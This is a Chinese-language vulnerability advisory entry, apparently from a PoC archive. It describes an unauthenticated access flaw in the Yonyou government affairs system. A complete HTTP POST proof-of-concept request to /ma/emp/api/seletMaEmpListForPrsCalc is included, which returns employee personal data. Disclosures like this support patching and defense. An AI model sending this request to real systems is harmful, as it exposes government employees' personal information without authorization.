---
title: 用友政务系统 /ma/emp/api/seletMaEmpListForPrsCalc 未授权访问漏洞
cve: ''
severity: 中危
type: 未授权访问
vendor: 用友
product: 用友政务系统
published: '2026-05-09'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/9hG6AIZC10LtXacuYZlibCxNaEhHsBStKAbpoD3Vpk_yeusSssyQPaUYQTg8wAx88hpP-fld3vwVz9Lc8IK-1rI7cfsyRwZ57KgGstDChvJx1XCr07H7T5PcYwQ9-aon1eQI-HcXkWA
references:
- https://www.ddpoc.com/DVB-2024-6359.html
- https://cn-sec.com/archives/2504783.html
- https://cn-sec.com/archives/2506102.html
- https://www.ufida168.com/case_detail/4312.html
- https://www.ufida168.com/case_detail/2990.html
---

# 用友政务系统 /ma/emp/api/seletMaEmpListForPrsCalc 未授权访问漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9hG6AIZC10LtXacuYZlibCxNaEhHsBStKAbpoD3Vpk_yeusSssyQPaUYQTg8wAx88hpP-fld3vwVz9Lc8IK-1rI7cfsyRwZ57KgGstDChvJx1XCr07H7T5PcYwQ9-aon1eQI-HcXkWA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：未授权访问
- **影响产品**：用友政务系统
- **收录日期**：2026-05-09
- **PoC 状态**：Public

## 描述

用友政务系统是用友网络科技股份有限公司专为政府机构和行政事业单位打造的一体化政务管理平台，涵盖预算管理、财务管理、人事管理、工资管理、资产管理和决策支持等核心业务模块，支持多级财政、多部门协同的复杂政务场景，广泛应用于各级政府部门、行政事业单位和公共机构。该系统 /ma/emp/api/seletMaEmpListForPrsCalc 接口存在未授权访问漏洞，未经身份认证的攻击者可直接访问该接口获取系统中的员工信息（包括员工编号、姓名、性别、组织机构代码等敏感数据），造成信息泄露。

## PoC

```http
POST /ma/emp/api/seletMaEmpListForPrsCalc HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_3) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/12.0.3 Safari/605.1.15
Content-Length: 26
Content-Type: application/json
Accept-Encoding: gzip
Connection: close

{"pageNum":1,"pageSize":1}
```

独立文件：[`pocs/2026/2026_用友政务系统-ma-emp-api-seletmaemplistforprscalc-未授权访问漏洞.http`](../../pocs/2026/2026_用友政务系统-ma-emp-api-seletmaemplistforprscalc-未授权访问漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://www.ddpoc.com/DVB-2024-6359.html
- https://cn-sec.com/archives/2504783.html
- https://cn-sec.com/archives/2506102.html
- https://www.ufida168.com/case_detail/4312.html
- https://www.ufida168.com/case_detail/2990.html
